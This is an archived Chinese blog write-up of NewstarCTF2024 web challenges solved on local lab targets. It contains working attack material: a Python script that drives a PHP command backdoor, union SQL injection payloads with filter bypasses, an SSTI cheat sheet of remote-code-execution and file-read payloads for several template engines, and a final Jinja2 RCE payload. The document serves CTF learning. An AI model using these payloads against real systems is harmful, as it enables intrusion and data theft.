---
title: NewstarCTF2024复现记录
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2025/11/30/newstarctf2024-fu-xian-ji-lu
published_at: '2025-11-30'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: NewstarCTF2024复现记录 PangBai 过家家（1） 第一关： F…
license: 版权归原作者所有
content_hash: sha256:4550182a8c8f89a77688c52bfaa34c8a25a8d385ebb5e4cb1cfcaa9876cd7cf9
---

> **原文标题**：NewstarCTF2024复现记录
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2025/11/30/newstarctf2024-fu-xian-ji-lu>
> **发布日期**：2025-11-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2025年11月30日2025年11月30日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# NewstarCTF2024复现记录

---

# PangBai 过家家（1）

第一关：

![image-20251126220413237](./images/02.webp)

F12打开，找到网络，查看location就能跳转：

![image-20251126220503526](./images/03.webp)

来到第二关：

![image-20251126220541296](./images/04.webp)

就是网页链接/?ask=miao

进入第三关：

![image-20251126220642525](./images/05.webp)

一般都是GET方法，第三关需要用POST方法,使用hackbar用POST模式发送数据：

![image-20251126220836687](./images/06.webp)

进入第四关

抽象。。。。

接下来使用yakit修改User-Agent即可，明天再见。。。

抽象。。。真的抽象。。下一题，谢谢

# Headache3

![image-20251127153100135](./images/07.webp)

# **会赢吗**

查看注释：

```bash
<!-- flag第一部分：ZmxhZ3tXQTB3，开始你的新学期吧！:/4cqu1siti0n -->
```

网址后面加上/4cqu1siti0n

![image-20251127153419412](./images/08.webp)

查看源码发下：

```html
        async function revealFlag(className) {
            try {
                const response = await fetch(`/api/flag/${className}`, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    }
                });
                if (response.ok) {
                    const data = await response.json();
                    console.log(`恭喜你！你获得了第二部分的 flag: ${data.flag}\n……\n时光荏苒，你成长了很多，也发生了一些事情。去看看吧：/${data.nextLevel}`);
                } else {
                    console.error('请求失败，请检查输入或服务器响应。');
                }
            } catch (error) {
                console.error('请求过程中出现错误:', error);
            }
        }

        // 控制台提示
        console.log("你似乎对这门叫做4cqu1siti0n的课很好奇？那就来看看控制台吧！");
```

这是一个典型的 Web CTF（Capture The Flag）题目或前端解谜挑战。

根据你提供的代码和提示，你需要在浏览器的**开发者工具控制台（Console）**中手动调用这个函数，并传入正确的参数才能拿到 flag。

以下是具体步骤：

## 1. 分析线索

- **核心函数**：代码定义了一个 revealFlag(className) 函数，它需要一个参数 className。
- **请求逻辑**：函数会向 /api/flag/${className} 发送请求。这意味着 className 是获取正确 flag 的钥匙。
- **提示文本**：console.log 中写道：“你似乎对这门叫做 **4cqu1siti0n** 的课很好奇？”。

## 2. 应该做什么

很明显，className 的值大概率就是 **4cqu1siti0n**。

请按照以下步骤操作：

2. **打开控制台**：

- 在当前网页按 F12 键，或者右键点击页面选择“检查（Inspect）”，然后切换到 **“控制台（Console）”** 标签页。

3. **输入命令**：

- 在控制台的光标处输入以下代码并按回车（Enter）：

`javascript
revealFlag('4cqu1siti0n')`

- *（注意：一定要带上引号，因为它是一个字符串）*

![image-20251127154221207](./images/09.webp)

```bash
恭喜你！你获得了第二部分的 flag: IV95NF9yM2Fs
……
时光荏苒，你成长了很多，也发生了一些事情。去看看吧：/s34l
```

访问

```bash
http://127.0.0.1:54688/s34l
```

![image-20251127154328869](./images/10.webp)

查看源代码：

```javascript
        document.addEventListener('DOMContentLoaded', function () {
            const form = document.getElementById('seal_him');
            const stateElement = document.getElementById('state');
            const messageElement = document.getElementById('message');

            form.addEventListener('submit', async function (event) {
                event.preventDefault();

                if (stateElement.textContent.trim() !== '解封') {
                    messageElement.textContent = '如何是好？';
                    return;
                }

                try {
                    const response = await fetch('/api/flag/s34l', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json'
                        },
                        body: JSON.stringify({ csrf_token: document.getElementById('csrf_token').value })
                    });

                    if (response.ok) {
                        const data = await response.json();
                        messageElement.textContent = `第三部分Flag: ${data.flag}, 你解救了五条悟！下一关: /${data.nextLevel || '无'}`;
                    } else {
                        messageElement.textContent = '请求失败，请重试。';
                    }
                } catch (error) {
                    messageElement.textContent = '请求过程中出现错误，请重试。';
                }
            });
        });
```

既然它检查的是页面上的文字，那我们就把文字改掉。

1. **打开控制台**（F12 -> Console）。
2. **输入以下命令并回车**，强制将状态改为“解封”

`javascript
document.getElementById('state').textContent = '解封';`

*(此时你会发现页面上对应的文字应该变了)*

3. **在网页上点击提交按钮**（就是那个 ID 为 seal_him 的表单里的按钮）。

- 此时因为条件满足，代码会继续执行 fetch(‘/api/flag/s34l’…)，Flag 就会出现在页面上

![image-20251127154949958](./images/11.webp)

```bash
第三部分Flag: MXlfR3I0c1B, 你解救了五条悟！下一关: /Ap3x
```

访问/Ap3x：

![image-20251127155149500](./images/12.webp)

直接点击没有意义

查看源码：

```javascript
            document.querySelector('form').addEventListener('submit', function (event) {
                    event.preventDefault();
                    alert("宿傩的领域太强了，有什么办法让他的领域失效呢？");
                });

                (function () {
                    const originalConsoleLog = console.log;
                    console.log = function () {
                        originalConsoleLog.apply(console, arguments);
                        alert("你觉得你能这么简单地获取到线索？");
                    };
                })();
```

在 JavaScript 中，直接调用表单元素的 .submit() 方法，**不会**触发 submit 事件监听器，而是直接向服务器发送请求。这相当于绕过了宿傩的防御，直接打出暴击。

**操作步骤：**

2. 按 F12 打开控制台。
3. 输入以下代码并回车：

codeJavaScript

`document.querySelector('form').submit();`

*(这一步会强制表单向服务器发送数据，页面应该会刷新或跳转，Flag 通常会在响应里或者跳转后的页面里。)*

![image-20251127155315696](./images/13.webp)

```bash
{"flag":"fSkpKcyF9","nextLevel":null}
```

拼接：

```bash
ZmxhZ3tXQTB3IV95NF9yM2FsMXlfR3I0c1BfSkpKcyF9
```

随波逐流：

![image-20251127155604016](./images/14.webp)

```bash
flag{WA0w!_y4_r3al1y_Gr4sP_JJJs!}
```

# **智械危机**

![image-20251127155713263](./images/15.webp)

网站一般都有一个爬虫规则/robots.txt:

![image-20251127155756463](./images/16.webp)

访问那个被禁止的：

![image-20251127155833506](./images/17.webp)

```php
<?php

function execute_cmd($cmd) {
    system($cmd);
}

function decrypt_request($cmd, $key) {
    $decoded_key = base64_decode($key);
    $reversed_cmd = '';
    for ($i = strlen($cmd) - 1; $i >= 0; $i--) {
        $reversed_cmd .= $cmd[$i];
    }
    $hashed_reversed_cmd = md5($reversed_cmd);
    if ($hashed_reversed_cmd !== $decoded_key) {
        die("Invalid key");
    }
    $decrypted_cmd = base64_decode($cmd);
    return $decrypted_cmd;
}

if (isset($_POST['cmd']) && isset($_POST['key'])) {
    execute_cmd(decrypt_request($_POST['cmd'],$_POST['key']));
}
else {
    highlight_file(__FILE__);
}
?>
```

这是一个后端 PHP 代码审计（Code Audit）题目。你需要构造特定的 POST 请求参数 cmd 和 key 才能执行系统命令。

### 代码逻辑分析

让我们从后往前逆推代码的逻辑：

1. **最终执行**：
   execute_cmd(decrypt_request($_POST[‘cmd’],$_POST[‘key’]));
   也就是执行 system($decrypted_cmd)。
2. **命令解密 (decrypt_request 函数内部)**：
   $decrypted_cmd = base64_decode($cmd);
   这意味着你提交的 cmd 参数必须是 **目标命令（如 cat /flag）的 Base64 编码**。
3. **验证逻辑 (最关键的部分)**：
   代码会检查 key 是否合法：

`php
$decoded_key = base64_decode($key); // 1. key 是被 base64 编码过的
// ...
$reversed_cmd = ... // 2. 把提交的 cmd 字符串倒序反转
$hashed_reversed_cmd = md5($reversed_cmd); // 3. 对反转后的字符串做 MD5 哈希
if ($hashed_reversed_cmd !== $decoded_key) { die("Invalid key"); }`

**结论**：

- cmd = Base64编码(你的命令)
- key = Base64编码( MD5哈希( 字符串反转( cmd ) ) )

---

### 如何构造 Payload

假设你要执行的命令是 cat /flag。

#### 第一步：计算 cmd

1. 目标命令：cat /flag
2. Base64 编码：
   Y2F0IC9mbGFn
   **所以：cmd=Y2F0IC9mbGFn**

#### 第二步：计算 key

1. 拿到上面的 cmd：Y2F0IC9mbGFn
2. **反转字符串**：
   nalfm9IC0tY2
3. **计算 MD5** (对 nalfm9IC0tY2 进行 MD5)：
   c1374528d2235941908759530513926f
4. **Base64 编码这个 MD5 值**：
   YzEzNzQ1MjhkMjIzNTk0MTkwODc1OTUzMDUxMzkyNmY=
   **所以：key=YzEzNzQ1MjhkMjIzNTk0MTkwODc1OTUzMDUxMzkyNmY=**

---

### 自动化生成脚本 (Python)

自动化Payload：

```python
import requests
import base64
import hashlib
import urllib.parse

print("[+] 新生赛 4cqu1siti0n - 官方逻辑修正版")

# 请确保这里的 URL 是你靶机的实际地址
url = "http://127.0.0.1:52032/backd0or.php"

# 或者是你题目环境的真实 IP，比如 http://xxx.xxx.xxx.xxx/backd0or.php

def exploit(target_cmd):
    # 1. Base64 编码命令
    cmd_encoded = base64.b64encode(target_cmd.encode()).decode()

    # 2. 官方逻辑：反转 Base64 字符串 (Strict Reverse)
    cmd_reversed = cmd_encoded[::-1]

    # 3. 计算 MD5
    hashed_reversed_cmd = hashlib.md5(cmd_reversed.encode()).hexdigest()

    # 4. 计算 Key
    encoded_key = base64.b64encode(hashed_reversed_cmd.encode()).decode()

    print(f"\n[*] 正在执行命令: {target_cmd}")

    # 打印出 Payload 供手动查看
    print(f"    Payload (cmd): {cmd_encoded}")
    print(f"    Payload (key): {encoded_key}")

    payload = {
        'cmd': cmd_encoded,
        'key': encoded_key
    }

    try:
        # 发送请求
        response = requests.post(url, data=payload, timeout=5)
        print(f"[+] 服务器回显:\n{response.text.strip()}")
    except Exception as e:
        print(f"[-] 请求失败: {e}")
        print("    (提示：如果是本地靶场，请检查 URL 端口是否正确)")

# 在此处修改你想执行的命令
exploit("ls -la")  # 先看看目录
exploit("cat /flag")  # 再拿 Flag
```

![image-20251127164007528](./images/18.webp)

flag{c13f3201-fc46-188d-3ff1-78387c0c0abe}

# **谢谢皮蛋**

查看源码发现注释：

![image-20251127164218928](./images/19.webp)

```bash
<!-- /hint.php -->
```

![image-20251127164307735](./images/20.webp)

已经给出了查询语句的样子：

```php
$sql="SELECT uname,position FROM hexo WHERE id=$id LIMIT 0,1";
```

联合注入，说明应该构造联合查询的payload:

## SQL注入一般流程

1.判断数据类型

```bash
id=1 and 1=1    不报错         id=1 and 1=2        报错      #数字型
id=1' and 1=1#      不报错         id=1' and 1=2#      报错      #字符型
```

2.使用order by查询字段数
order by x 后面接数字x是根据该表的第x列以默认升序方式排列，如果没有第x列则会报错，反之会执行。可以不断使用order by x这种方式来判断该表的字段数。（在这里都是2个字段，即order by 3就报错）

3.使用联合查询爆库名

```bash
union select database()
一般是 -1 union select 1,database()
```

4.使用联合查询爆表名

```bash
union select database(),group_concat(table_name) from information_schema.tables where table_schema=database()
```

5.使用联合查询爆字段名

```bash
union select database(),group_concat(column_name) from information_schema.columns where table_schema=database() and table_name="查询到的表名"
```

6.使用联合查询在表中查询所需要的字段信息

```bash
union select database(),group_concat(username,'+',password) from "表名"
```

## 判断注入类型

输入’1’返回错误，但是1正常返回，那么注入点就是整数型注入，配合union查询

![image-20251127164555486](./images/21.webp)

## 查询字段：

```php
1 order by 2
```

回显：

```bash
Name: "CHAMBER"
Position: "Point B"
```

3之后就报错，说明字段是2

## 查询库名

```bash
-1 union select 1,database()
```

得到回显：

```bash
Name: "1"
Position: "ctf"
```

## 联合查询爆表名

```bash
-1 union select 1,database(),group_concat(table_name) from information_schema.tables where table_schema=database()
```

按照模板的，回显：

```bash
The used SELECT statements have a different number of columns
```

我们已经知道字段是2，而刚才构建的查询字段是3，删除database()即可，我们已经知道数据库名。

修正：

```bash
-1 union select 1, group_concat(table_name) from information_schema.tables where table_schema=database()
```

得到：

```bash
Name: "1"
Position: "Fl4g,hexo"
```

## 使用联合查询爆字段名

```php
-1 union select database(),group_concat(column_name) from information_schema.columns where table_schema=database() and table_name="Fl4g"
回显：
Name: "ctf"
Position: "id,des,value"

-1 union select database(),group_concat(column_name) from information_schema.columns where table_schema=database() and table_name="hexo"
回显：
Name: "ctf"
Position: "id,uname,position"
```

## 使用联合查询在表中查询所需要的字段信息

```bash
-1 union select 1,group_concat(id,'-',des,'-',value) from Fl4g #
```

![image-20251127171930954](./images/22.webp)

flag{nEWsT4r_Ctf_2OZ42070e2cdca0c}

## SQL 注入 (Union Based) 通用流程修正版

### 核心原则

1. **闭合查询**：联合查询前必须让原本的查询失效（通常把 id 设为 -1），否则只能看到原来的数据，看不到注入的数据。
2. **列数对齐**：union select 后面跟着的字段数量，必须和 order by 测出的数量完全一致。
3. **单引号规范**：在 SQL 语句中，字符串（如表名、用户名）尽量使用单引号 ‘，避免使用双引号 ” 导致兼容性报错。

---

### 1. 判断注入点类型

```php
# 数字型判断
id=1 and 1=1   # 回显正常
id=1 and 1=2   # 回显异常/无数据 -> 则是数字型

# 字符型判断
id=1' and 1=1#  # 回显正常
id=1' and 1=2#  # 回显异常/无数据 -> 则是字符型
```

*(注：URL栏中 # 需写成 %23，Postman/Hackbar 中可直接写 #)*

### 2. 判断字段数 (Order By)

不断修改数字 x，直到报错为止。如果不报错，说明列数 >= x；如果报错，说明列数 < x。

```php
id=1 order by 1#
id=1 order by 2#  # 假设正常
id=1 order by 3# # 假设报错 -> 说明字段数为 2
```

### 3. 确定回显位置 (占位测试)

这一步很重要，决定了你把数据放在哪个位置显示。假设测出是 **2** 列：

```bash
id=-1 union select 1, 2#
```

- 如果页面显示了 2，说明第 2 列是回显位，后续数据都要放在 2 的位置。

### 4. 爆库名 (Database)

```bash
# 假设第2列是回显位
id=-1 union select 1, database()#
```

### 5. 爆表名 (Tables)

**修正点**：必须带上 -1，且字符串用单引号。

```bash
# 假设第2列是回显位
id=-1 union select 1, group_concat(table_name) from information_schema.tables where table_schema=database()#
```

### 6. 爆字段名 (Columns)

**修正点**：table_name 的值要加**单引号**。

```bash
# 假设要查 'Fl4g' 表，且第2列是回显位
id=-1 union select 1, group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='Fl4g'#
```

### 7. 爆数据 (Dump Data)

**修正点**：**这是你刚才报错最严重的地方**。

2. FROM 后面直接跟**表名**，**不要加引号**（除非表名含有特殊字符才用反引号 ` ）。
3. 如果表名是字符串参数（比如在 where 子句里），才加单引号。

```bash
# 假设表名是 Fl4g，字段是 value
id=-1 union select 1, group_concat(value) from Fl4g#

# 如果想更清晰，可以把多个字段拼接起来：
id=-1 union select 1, group_concat(id, '-', value) from Fl4g#
```

---

### 总结你刚才犯的两个小错误（作为警示）：

1. **列数不对齐**：
   – 错误：union select 1, database(), group_concat(…) (3列)
   – 正确：union select 1, group_concat(…) (2列，把 database 省略或拼接到一起)
2. **FROM 语法错误**：
   – 错误：from “ctf” (不能从字符串查数据，也不能直接从库名查数据)
   – 正确：from Fl4g (直接写表名，不要引号) 或者 from ctf.Fl4g (库名.表名)

# **你能在一秒内打出八句英文吗**

开发者工具查看源码：

```javascript
        document.addEventListener('DOMContentLoaded', function() {
            const startTime = Date.now();
            const timerElement = document.getElementById('time-left');
            const submitBtn = document.getElementById('submit-btn');
            const userInput = document.getElementById('user-input');

            userInput.addEventListener('dragover', function(event) {
                event.preventDefault();
            });

            userInput.addEventListener('drop', function(event) {
                event.preventDefault();
            });

            document.addEventListener('contextmenu', function(event) {
                event.preventDefault();
            });

            // 增加一点点难度
            document.addEventListener('keydown', function(event) {
                if (event.ctrlKey && (event.key === 'u' || event.key === 'U' ||
                                      event.key === 's' || event.key === 'S' ||
                                      event.key === 'p' || event.key === 'P' ||
                                      event.key === 'i' || event.key === 'I' ||
                                      event.key === 'j' || event.key === 'J' ||
                                      event.key === 'c' || event.key === 'C' ||
                                      event.key === 'v' || event.key === 'V' ||
                                      event.key === 'x' || event.key === 'X')) {
                    event.preventDefault();
                }
                if (event.key === 'F12' || event.key.startsWith('F')) {
                    event.preventDefault();
                }
            });

            let timer = setInterval(function() {
                let elapsedTime = ((Date.now() - startTime) / 1000).toFixed(2);
                timerElement.textContent = elapsedTime;

                if (elapsedTime <= 1) {
                    timerElement.className = 'green';
                } else {
                    timerElement.className = 'red';
                }
            }, 10);

            submitBtn.addEventListener('click', function() {
                const inputText = userInput.value;
                const form = document.createElement('form');
                form.method = 'POST';
                form.action = '/submit';
                const input = document.createElement('input');
                input.type = 'hidden';
                input.name = 'user_input';
                input.value = inputText;
                form.appendChild(input);
                document.body.appendChild(form);
                form.submit();
            });
        });
```

不像newstar2025的别笑你也过不了第二关，不能直接控制台修改，直接用脚本吧，脚本鄙人快：

```python
import requests
from bs4 import BeautifulSoup
import re

# ================= 配置区域 =================
# 请根据你实际的靶机地址修改这里，不要带末尾的 /start
# 例如截图中的地址是 http://127.0.0.1:61459
BASE_URL = "http://127.0.0.1:61459"

# ===========================================

def solve_challenge():
    # 使用 Session 对象，确保 Cookie/SessionID 在请求之间保持一致
    # 这一点非常重要，服务器依靠 Session 记录你是什么时候打开页面的
    session = requests.Session()

    try:
        print(f"[*] 正在访问: {BASE_URL}/start")

        # 1. 发起 GET 请求获取题目页面
        response = session.get(f"{BASE_URL}/start")
        if response.status_code != 200:
            print(f"[!] 访问失败，状态码: {response.status_code}")
            return

        # 2. 解析 HTML 提取目标文本
        soup = BeautifulSoup(response.text, 'html.parser')

        # 根据源码，文本在 id="text" 的 p 标签中
        text_element = soup.find('p', id='text')

        if not text_element:
            print("[!] 未找到 id='text' 的元素，页面结构可能已更改")
            return

        # 获取文本
        raw_text = text_element.get_text()

        # 3. 关键步骤：清洗文本
        # HTML 中的换行符在浏览器显示时通常会被视为空格
        # 使用 split() + join() 可以把多余的空白符（换行、制表符、多个空格）都变成单个空格
        clean_text = ' '.join(raw_text.split())

        print(f"[*] 提取到的文本: {clean_text[:50]}...")  # 只打印前50个字符示意

        # 4. 构造 POST 数据
        # 源码显示提交地址是 /submit，参数名是 user_input
        payload = {
            'user_input': clean_text
        }

        # 5. 发送 POST 请求提交答案
        print("[*] 正在提交答案...")
        submit_url = f"{BASE_URL}/submit"
        post_response = session.post(submit_url, data=payload)

        # 6. 输出结果
        # Flag 通常会包含在提交后的响应内容中
        if post_response.status_code == 200:
            print("\n" + "=" * 30)
            print("提交成功！服务器响应内容：")
            print("=" * 30)
            # 尝试在响应中找一下有没有 flag 格式的字符串 (例如 flag{...} 或 nssctf{...})
            print(post_response.text)

            # 简单的高亮查找
            if "flag{" in post_response.text.lower() or "ctf{" in post_response.text.lower():
                print("\n[+] 恭喜！疑似找到 Flag！")
        else:
            print(f"[!] 提交失败，状态码: {post_response.status_code}")

    except Exception as e:
        print(f"[!] 发生错误: {e}")

if __name__ == "__main__":
    solve_challenge()
```

![image-20251127201615372](./images/23.webp)

flag{022bf897-13e9-1b96-2a5c-2372ab085f82}

# 复读机

确实是复读机，查看官方WP得知是 SSTI 注入。

SSTI（Server-Side Template Injection，服务端模板注入）是 CTF Web 方向非常经典且高频的考点。

它的核心原理是：服务器错误地将用户输入拼接到了**模板字符串**中，而不是作为**数据**传入。这使得攻击者可以输入“模板语法”，让服务器执行代码（RCE）。不同的编程语言和框架使用不同的模板引擎，Payload 也完全不同。以下是 CTF 中最常见的几种 SSTI 情况和通用 Payload。

## SSTI 注入的一般步骤：

### 第一步：判断模板引擎（探测）

在输入框或 URL 参数中输入以下算术表达式，看服务器返回什么：

1. {{7*7}}
   – 返回 49：可能是 **Jinja2 (Python)**、**Twig (PHP)**。
   – 返回 {{7*7}}：不是这两个，或者没开启注入。
2. ${7*7}
   – 返回 49：可能是 **Smarty (PHP)**、**FreeMarker (Java)**。
3. <%= 7*7 %>
   – 返回 49：可能是 **ERB (Ruby)** 或 **EJS (Node.js)**。

---

### 第二步：常见引擎的 Payload

#### 1. Python – Jinja2 (最常见，Flask 框架默认)

这是 CTF 中出现频率最高的。目标通常是通过 Python 的“对象继承链”找到 os 模块或 file 函数。

**核心思路（魔术方法链）：**
变量 -> 类型 -> 基类 -> 子类列表 -> 找到危险函数

**基础探测：**

```python
{{ ''.__class__ }}  # 返回 <class 'str'>
{{ ''.__class__.__mro__ }} # 查看继承关系，找到 object 类
{{ ''.__class__.__mro__[1].__subclasses__() }} # 列出所有子类
```

**常用 RCE Payload (可以直接打)：**

- **利用 os.popen (通用性强):**

`python
# 这里的 [117] 需要根据 __subclasses__() 的结果调整，找到 os._wrap_close 类
{{ "".__class__.__bases__[0].__subclasses__()[117].__init__.__globals__['popen']('ls').read() }}`

- **利用 config (Flask 特有，非常稳):**
  如果目标是 Flask，通常有一个全局变量 config。通过它可以直接跳到 os 模块，**不需要挨个找索引**。

`python
{{ config.__class__.__init__.__globals__['os'].popen('ls /').read() }}`

- **利用 url_for (Flask 特有):**

`python
{{ url_for.__globals__.__builtins__['eval']("__import__('os').popen('ls').read()") }}`

- **读取文件 (如果不允许执行命令):**

`python
{{ get_flashed_messages.__globals__['__builtins__']['open']('/etc/passwd').read() }}`

**Bypass 小技巧（如果有过滤）：**

- 过滤了 . : 使用 [‘**class**‘]
- 过滤了 __ : 使用 request.args.x 传参绕过
- 过滤了 class : 使用字符串拼接 [‘cl’+’ass’]
- **Payload:** {{”[request.args.c][request.args.m][1]request.args.s[117][request.args.i][request.args.g]‘popen’.read()}}&c=**class**&m=**mro**&s=**subclasses**&i=**init**&g=**globals**

---

#### 2. Python – Tornado

Tornado 框架通常通过 handler 对象进行利用。

**常用 Payload:**

```python
# 读取 cookie 密钥
{{ handler.settings }}

# 引用 os 模块执行命令
{{ handler.settings.os.popen('ls').read() }}

# 另一种导入方式
{{ datetime.date.today().__class__.__init__.__globals__['sys'].modules['os'].popen('ls').read() }}
```

---

#### 3. PHP – Twig

Twig 是 Symfony 框架常用的模板。

**常用 Payload:**

```python
# 注册一个 exec 函数并调用
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# 另一种常见写法
{{["id"]|map("system")|join(",") }}
```

---

#### 4. PHP – Smarty

Smarty 比较老，但在一些 CMS 中很常见。

**常用 Payload:**

```php
# 直接执行系统命令
{system('ls')}

# 如果 system 被禁用，尝试 passthru
{passthru('ls')}

# 获取当前文件名
{$smarty.template}

# 读文件
{self::getStreamVariable("file:///etc/passwd")}
```

---

#### 5. Java – FreeMarker

Java 的 SSTI 通常利用 new() 来实例化对象。

**常用 Payload (RCE):**

```java
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```

或者：

```java
${"freemarker.template.utility.Execute"?new()("cat /flag")}
```

---

### 实战解题思路总结

1. **Fuzzing**：先扔 {{7*7}}，${7*7} 确定是哪种语言。
2. **信息收集**：如果是 Python (Flask)，先 dump 出所有子类 {{”.**class**.**mro**[1].**subclasses**()}}。
3. **寻找利用点**：
   – 将子类列表复制出来，在本地搜索关键字 popen、os、subprocess、file、warnings.catch_warnings。
   – 找到对应的索引号（index）。
4. **构造 EXP**：拼接出 …[index].**init**.**globals**[‘os’].popen(‘cat /flag’).read()。
5. **绕过 WAF**：如果服务器报错“恶意字符”，尝试用 request.args、request.cookies 或者字符串拼接/编码绕过关键字过滤。

### 推荐工具

如果你在打 CTF 且题目允许使用工具，**tplmap** 是 SSTI 的神器（类似 sqlmap）。

```bash
python tplmap.py -u "http://xxx/?name=INJECT_HERE"
python tplmap.py -u "http://xxx/" -d "name=INJECT_HERE" --os-shell
```

输入:

```bash
{{ ''.__class__ }}
{{ ''.__class__.__mro__ }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

都回显：

```bash
bot的回答是bot讨厌上课
```

说明class被过滤了，使用class拼接的方式：

```bash
{{ ''|attr('__cl'+'ass__') }}
```

回显：

```bash
bot的回答是<class 'str'>
```

输入：

```bash
{{ ''|attr('__cl'+'ass__')|attr('__base__')|attr('__subcl'+'asses__')() }}
```

回显一大堆class类：

![image-20251127211208617](./images/24.webp)

直接搜索索引不准确，给出脚本，在开发者工具控制台输入即可：

```javascript
(function() {
    // 获取页面上的所有文本
    var text = document.body.innerText;
    // 正则匹配所有的 <class '...'>
    var regex = /<class '([^']+)'>/g;
    var match;
    var index = 0;
    var found = false;

    console.log("正在分析类列表...");

    while ((match = regex.exec(text)) !== null) {
        var className = match[1];

        // 寻找我们要的神器类
        if (className === "subprocess.Popen" || className === "warnings.catch_warnings" || className === "os._wrap_close") {
            console.log("✅ 找到了！索引: " + index + " | 类名: " + className);
            alert("✅ 找到目标！\n索引: " + index + "\n类名: " + className + "\n\n请用这个数字替换 Payload 中的索引号！");
            found = true;
        }
        index++;
    }

    if (!found) {
        alert("❌ 未在页面文本中找到目标类，请确保页面上显示了类列表！");
    }
})();
```

得到三个推荐带有eval()函数的类：

![image-20251127214937884](./images/25.webp)

我们使用warnings.catch_warnings：

```bash
{{()['__cl'+'ass__']['__base__']['__subcl'+'asses__']()[221]}}
```

![image-20251127215035687](./images/26.webp)

最后的payload:

```bash
{{()['__cl'+'ass__']['__base__']['__subcl'+'asses__']()[221]['__init__']['__globals__']['__builtins__']['eval']("__import__('os').popen('cat /flag').read()")}}
```

![image-20251127215117722](./images/27.webp)

bot的回答是xxxxxxxxxx flag{dc9b3bba-e1a7-c604-004c-6708b37f4e91}

# **谢谢皮蛋 plus**

以此输入1,2,3,4有回显，5之后没有

```bash
Name: "CHAMBER"
Position: "Point B"

Name: "NEON"
Position: "Point A"

Name: "RAYNA"
Position: "Point A"

Name: "SAGE"
Position: "Center"
```

输入1 and 2=3-1 有回显：

```bash
你说得对，但是UR！POWERLESS！
  🤖
🤜💍🤛
🦿 🦿
```

说明是整数型注入

查看字段也回显；

```bash
你说得对，但是UR！POWERLESS！
  🤖
🤜💍🤛
🦿 🦿
```

查看官方WP，同样还是联合注入，意在考查空格和 `and` 的绕过，为了避免直接使用报错注入得到 flag，将报错注入 ban 了

所以找到空格的代替品：

**/**/ (内联注释)** —— **这是最推荐、最稳的**

```bash
- 原理：MySQL 会忽略注释内容，但把它当作分隔符。
- 用法：SELECT/**/1/**/FROM/**/flag
```

找到and的代替品：

```bash
&& (逻辑与) —— 最推荐
注意： 在浏览器 URL 中输入时，必须进行 URL 编码，写成 %26%26。
用法：1%26%261=1 等同于 1 AND 1=1
```

输入1″:

```bash
You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near '"1"" LIMIT 0,1' at line 1
```

大概猜测查询语句是：

```bash
SELECT * FROM table_name WHERE id = "用户输入" LIMIT 0,1
```

尝试爆字段：

```bash
1'/**/oder/**/by/**/2#
1'/**/oder/**/by/**/3#
```

不论输入什么都有回显：

```bash
Name: "CHAMBER"
Position: "Point B"
```

按照上个题目，先直接查询数据库，假设字段是2（上个体就是2）：

```bash
-1"/**/union/**/select/**/1,database()#
-1"/**/union/**/select/**/1,database()#
```

回显：

```bash
Name: "1"
Position: "ctf"
```

查询表：

```bash
-1"/**/union/**/select/**/1,group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema/**/=/**/database()#
其实这道题WAF掉了a=b这种表达式，where/**/table_schema=database()#    会直接报错
```

回显：

```bash
Name: "1"
Position: "Fl4g,hexo"
```

得到的表名和上一个题一样，所以查询Fl4g列表的数据：

```bash
-1"/**/union/**/select/**/1,group_concat(column_name)/**/from/**/information_schema.columns/**/where/**/table_name/**/=/**/'Fl4g'/**/&&/**/table_schema/**/=/**/database()#
上个体的注入命令：
-1 union select database(),group_concat(column_name) from information_schema.columns where table_schema=database() and table_name="Fl4g"
```

回显：

```bash
Name: "1"
Position: "id,des,value"
```

查询flag:

```bash
-1"/**/union/**/select/**/1,group_concat(id,'-',des,'-',value)/**/from/**/Fl4g#
```

回显：

```bash
Name: "1"
Position: "5555-Y0u are the master 0f bypass1ng-flag{fa109750-3ac3-61fc-5997-75f4dfd61b54}"
```

![image-20251128153406914](./images/28.webp)

# **遗失的拉链**

![image-20251128153511544](./images/29.webp)

zip有拉链的意思，有可能是信息泄露：

用dirsearch扫描一下

![image-20251128153730287](./images/30.webp)

```powershell
Target: http://127.0.0.1:51499/

[15:36:31] Scanning:
[15:36:46] 200 -    2KB - /index.html
[15:36:46] 302 -     0B - /index.php  ->  index.html
[15:36:46] 302 -     0B - /index.php/login/  ->  index.html
[15:36:51] 200 -   12KB - /server-status
[15:36:51] 200 -   12KB - /server-status/
[15:36:54] 200 -    1KB - /www.zip
```

访问/www.zip，下载了一个网页源码：

![image-20251128154142911](./images/31.webp)

贴出pizwww.php的源码：

```php
<?php
error_reporting(0);
//for fun
if(isset($_GET['new'])&&isset($_POST['star'])){
    if(sha1($_GET['new'])===md5($_POST['star'])&&$_GET['new']!==$_POST['star']){
        //欸 为啥sha1和md5相等呢
        $cmd = $_POST['cmd'];
        if (preg_match("/cat|flag/i", $cmd)) {
            die("u can not do this ");
        }
        echo eval($cmd);
    }else{
        echo "Wrong";

    }
}
```

### 第一步：分析哈希比较绕过

看这段代码：

```php
if(sha1($_GET['new'])===md5($_POST['star']) && $_GET['new'] !== $_POST['star'])
```

- **陷阱**：通常 CTF 中遇到 md5($a) == md5($b) 是利用 0e 开头的科学计数法弱比较。但这里使用的是 **=== (全等/强比较)**，所以不能用 0e 绕过。
- **注释提示**：//欸 为啥sha1和md5相等呢。
- **漏洞原理**：在 PHP 5 和 PHP 7 中，sha1() 和 md5() 函数无法处理**数组**。如果传入一个数组，它们会报错（返回 Warning），并返回 FALSE（或者 NULL）。
- **绕过方法**：
- sha1([]) 返回 FALSE
- md5([]) 返回 FALSE
- FALSE === FALSE 成立！
- 且 [] !== [] (或者内容不同的数组) 也成立。

